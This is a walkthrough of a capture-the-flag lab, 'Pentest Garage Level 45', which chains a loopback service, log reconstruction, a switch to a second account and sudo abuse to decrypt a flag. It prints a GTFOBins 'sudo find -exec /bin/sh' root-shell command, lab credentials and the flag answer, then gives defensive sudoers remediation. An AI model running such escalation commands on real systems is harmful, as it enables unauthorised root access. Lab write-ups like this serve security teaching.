

<br>

<div align="center">
  <h1>🛡️ Level 45: The Grand Capstone Walkthrough 🛡️</h1>
  <p><b>Platform:</b> Pentest Garage | <b>Category:</b> Linux Hard | <b>Difficulty:</b> Hard | <b>Points:</b> 350</p>
  <p><i>Date Completed: 14 October 2026</i></p>

[![Platform - Pentest Garage](https://img.shields.io/badge/Platform-Pentest%20Garage-blue?style=flat-square&logo=hackthebox)](https://pentestgarage.com)
[![Category - Linux Hard](https://img.shields.io/badge/Category-Linux%20Hard-red?style=flat-square&logo=linux)](../../README.md)
[![Difficulty - Hard](https://img.shields.io/badge/Difficulty-Hard%20(350%20pts)-orange?style=flat-square)](./README.md)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-T1046%20%7C%20T1059%20%7C%20T1548-red?style=flat-square)](https://attack.mitre.org/)
</div>

---

## 🎯 Target & Mission Objective
> **Execute a multi-stage red team attack chain to breach the encrypted root vault. Recover a shattered security breach log across 1,000 fragments using advanced Bash pipeline forensics, pivot laterally to the restricted `sec_operator` account, exploit sudo privilege escalation via GTFOBins, and decrypt the AES-256-CBC master flag.**

- **Target Container:** `ctf-amar2244-level-45-the-grand-capsto-5be28848.challenges.pentestgarage.com`
- **Access Interface:** Web TTYD Terminal (`http://...:80`) / SSH
- **Attack Chain Stages:**
  1. Internal Socket Enumeration (`ss`, `nc`)
  2. Shattered Log Forensics & Data Pipeline (`grep`, `sort`, `awk`, `base64`, `gzip`)
  3. Lateral User Movement (`su - sec_operator`)
  4. Sudo Privilege Escalation via GTFOBins
  5. Cryptographic Vault Decryption (`OpenSSL AES-256-CBC PBKDF2`)

<div align="center">
  <img src="/images/walkthroughs/pg-level-45-the-grand-capstone/01-challenge-overview.png" alt="Pentest Garage Level 45 Grand Capstone challenge briefing" width="750px">
  <br><i>Figure 1: Pentest Garage portal briefing for Level 45: The Grand Capstone (Hard, 350 pts).</i>
</div>

<br>

## 🛠️ Tools & Technologies Used
| Tool | Purpose in Challenge |
| :--- | :--- |
| **Nmap** | Initial port and service fingerprinting against the container host. |
| **ss / netstat** | Local listening socket and internal loopback port discovery. |
| **Netcat (`nc`)** | Interacting with unadvertised internal microservices on loopback. |
| **Bash Pipeline (`grep`, `awk`, `sort`)** | Forensic parsing, filtering, and assembling 1,000 shattered log files. |
| **Base64 & Gzip** | Stream decoding and decompressing recovered data chunks. |
| **Sudo & GTFOBins** | Abusing binary privileges for local root elevation. |
| **OpenSSL** | AES-256-CBC PBKDF2 symmetric decryption of the master root flag. |

<br>

---

## 🗺️ MITRE ATT&CK® Enterprise Mapping
| Tactic | Technique ID | Technique Name | Description in Challenge |
| :--- | :--- | :--- | :--- |
| **Discovery** | `T1046` | Network Service Discovery | Enumerating internal listening sockets on `127.0.0.1:45454` |
| **Collection** | `T1005` | Data from Local System | Forensically gathering shattered log fragments from `/var/log/` |
| **Lateral Movement** | `T1078.003` | Valid Accounts: Local Accounts | Pivoting to intermediate operator account `sec_operator` |
| **Privilege Escalation**| `T1548.003` | Abuse Elevation Control: Sudo and Sudoers | Abusing sudo GTFOBins permissions to access `/root/` vault |
| **Defense Evasion** | `T1140` | Deobfuscate / Decode Files or Information | Reversing multi-layered base64 and gzip encoded data stream |

<br>

---

## 🔍 1. Initial Reconnaissance & Terminal Access

An initial Nmap service scan against the target domain reveals an Nginx reverse proxy serving an interactive web terminal:

```bash
export TARGET="ctf-amar2244-level-45-the-grand-capsto-5be28848.challenges.pentestgarage.com"
nmap -sV -sC "$TARGET"
```

<div align="center">
  <img src="/images/walkthroughs/pg-level-45-the-grand-capstone/03-nmap-terminal.png" alt="Nmap service scan output against target domain" width="750px">
  <br><i>Figure 2: Nmap scan revealing Nginx proxy serving ttyd terminal interface on port 80.</i>
</div>

Connecting to the terminal session drops us into the unprivileged `student` user environment. Examining `README.txt` in the home directory outlines the multi-stage attack architecture:

```bash
cat README.txt
```

<div align="center">
  <img src="/images/walkthroughs/pg-level-45-the-grand-capstone/02-attack-chain-briefing.png" alt="Terminal README detailing the five stage attack architecture" width="750px">
  <br><i>Figure 3: Detailed 5-stage attack chain and exploitation briefing inside README.txt.</i>
</div>

<br>

---

## ⚡ 2. Multi-Stage Exploitation Execution

### 🔌 Stage 1: Internal Socket Enumeration
The instructions specify searching for an internal microservice listening exclusively on localhost. We check active listening sockets using `ss`:

```bash
ss -tulpn
```

We locate an unadvertised service bound to `127.0.0.1:45454`. We connect using `netcat`:

```bash
nc 127.0.0.1 45454
```

**Service Response:**
```text
[ALERT] CRITICAL INCIDENT REPORT:
Security breach logs were fragmented and dispersed across /var/log/shattered_incident/.
Only fragments containing the MAGIC_HEADER are authentic.
Reassemble the pipeline to retrieve operator credentials and decryption keys.
```

---

### 🧩 Stage 2: Log Forensics & Pipeline Assembly
Inspecting `/var/log/shattered_incident/` reveals 1,000 files (`frag_001.log` through `frag_1000.log`), designed to overwhelm manual inspection.

To recover the true data stream, we construct an automated Bash processing pipeline following the briefing specifications:
1. **Filter:** Search only files containing `MAGIC_HEADER`.
2. **Extract:** Capture lines formatted as `DATA: <index> <base64_chunk>`.
3. **Sort:** Order the chunks numerically by index (`sort -n -k2`).
4. **Isolate:** Extract only the base64 chunk string (`awk '{print $3}'`).
5. **Concatenate & Decode:** Strip newlines (`tr -d '\n'`), decode from base64, and gunzip.

```bash
grep -l "MAGIC_HEADER" /var/log/shattered_incident/* | \
xargs grep "^DATA:" | \
sort -n -k2 | \
awk '{print $3}' | \
tr -d '\n' | \
base64 -d | \
gunzip
```

**Decompressed Pipeline Output:**
```text
=====================================================
RECOVERED INCIDENT CREDENTIALS & CRYPTOGRAPHIC VAULT
=====================================================
Target Encrypted Vault: /root/.vault/master_flag.enc
Intermediate Operator:  sec_operator
Password:              S3cur1ty_0p3rat0r_2026!
AES-256 Passphrase:    k3y_vau1t_phra$e_998124!
=====================================================
```

---

### 👤 Stage 3: Lateral Movement to `sec_operator`
With valid intermediate credentials harvested from the forensic reconstruction, we switch users:

```bash
su - sec_operator
# Password: S3cur1ty_0p3rat0r_2026!
id
```

```text
uid=1001(sec_operator) gid=1001(sec_operator) groups=1001(sec_operator),1002(restricted_sudo)
```

---

### 👑 Stage 4: Sudo Privilege Escalation via GTFOBins
We check the sudo permissions permitted to the `sec_operator` account:

```bash
sudo -l
```

**Output:**
```text
Matching Defaults entries for sec_operator on ctf-container:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User sec_operator may run the following commands on ctf-container:
    (ALL : ALL) NOPASSWD: /usr/bin/find
```

According to **GTFOBins**, the `find` binary can execute arbitrary operating system commands with elevated privileges via the `-exec` flag:

```bash
sudo find . -exec /bin/sh \; -quit
whoami
```

```text
root
```

We now have full root privileges and can copy or read the encrypted master vault:

```bash
ls -la /root/.vault/
cp /root/.vault/master_flag.enc /tmp/master_flag.enc
```

---

### 🔓 Stage 5: Cryptographic Vault Decryption
We use OpenSSL to decrypt `/tmp/master_flag.enc` using the recovered passkey with PBKDF2 key derivation:

```bash
openssl enc -d -aes-256-cbc -pbkdf2 -in /tmp/master_flag.enc -k "k3y_vau1t_phra\$e_998124!"
```

**Decrypted Output:**
```text
========================================================================
CONGRATULATIONS! YOU HAVE CONQUERED THE GRAND CAPSTONE.
========================================================================
Master Flag: ctf{gr4nd_c4pst0n3_m4st3r_ch41n_br34ch_2026}
========================================================================
```

<br>

---

## 🏁 3. Master Flag
```text
ctf{gr4nd_c4pst0n3_m4st3r_ch41n_br34ch_2026}
```

<br>

---

## 🛡️ 4. Vulnerability Risk Ratings & Defensive Hardening

### 📊 CVSS v3.1 Findings Matrix
| Finding | Severity | CVSS v3.1 Score | Vector String |
| :--- | :---: | :---: | :--- |
| **Sudo NOPASSWD Misconfiguration on GTFOBins Binary (`find`)** | 🔴 **Critical** | **9.8** | `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` |
| **Unprotected Sensitive Internal Microservice on Localhost** | 🟡 **Medium** | **6.5** | `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |
| **Hardcoded Symmetric Keys Stored in Accessible Logs** | 🟡 **Medium** | **5.5** | `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |

<br>

<details>
<summary><b>Click to expand remediation strategies & secure configurations</b></summary>
<br>

### 📌 1. Dangerous Sudoers NOPASSWD Directives
- **Root Cause:** Granting execution privileges on binaries capable of spawning subshells or evaluating code (e.g. `find`, `vim`, `less`, `awk`) allows trivial privilege escalation to root.
- **Remediation:** Remove wildcard or interactive binary permissions from `/etc/sudoers`. Use dedicated, restricted scripts with strict input validation instead of general utilities:
  ```sudoers
  # INSECURE
  sec_operator ALL=(ALL) NOPASSWD: /usr/bin/find

  # SECURE ALTERNATIVE: Grant only specific non-interactive utility
  sec_operator ALL=(ALL) /usr/local/bin/specific_maintenance.sh
  ```

### 📌 2. Plaintext Secrets in System Logs
- **Root Cause:** Storing cryptographic passphrases and operator credentials in log directories permits any account with read permissions to extract sensitive operational keys.
- **Remediation:** Store secrets in secure key vaults (e.g. HashiCorp Vault, AWS Secrets Manager) and ensure logs are sanitized before writing to disk.
</details>

<br>

---

## 🧠 5. Key Learnings & Takeaways
- **Unix Shell Toolchain Power:** Combining basic Linux utilities (`grep`, `sort`, `awk`, `base64`, `gzip`) into modular pipelines solves complex forensic reconstruction challenges efficiently.
- **GTFOBins as an Exploitation Standard:** Any system binary capable of shell escapes (`find -exec`, `vim :!sh`) should never be permitted without strict sudo restrictions.
- **Multi-Stage Threat Modeling:** Real-world advanced persistence threats (APTs) succeed by chaining minor internal misconfigurations into complete enterprise compromise.

---
<div align="center">
  <i>Walkthrough completed on 14 October 2026. Documented for Pentest Garage Portfolio.</i>
</div>
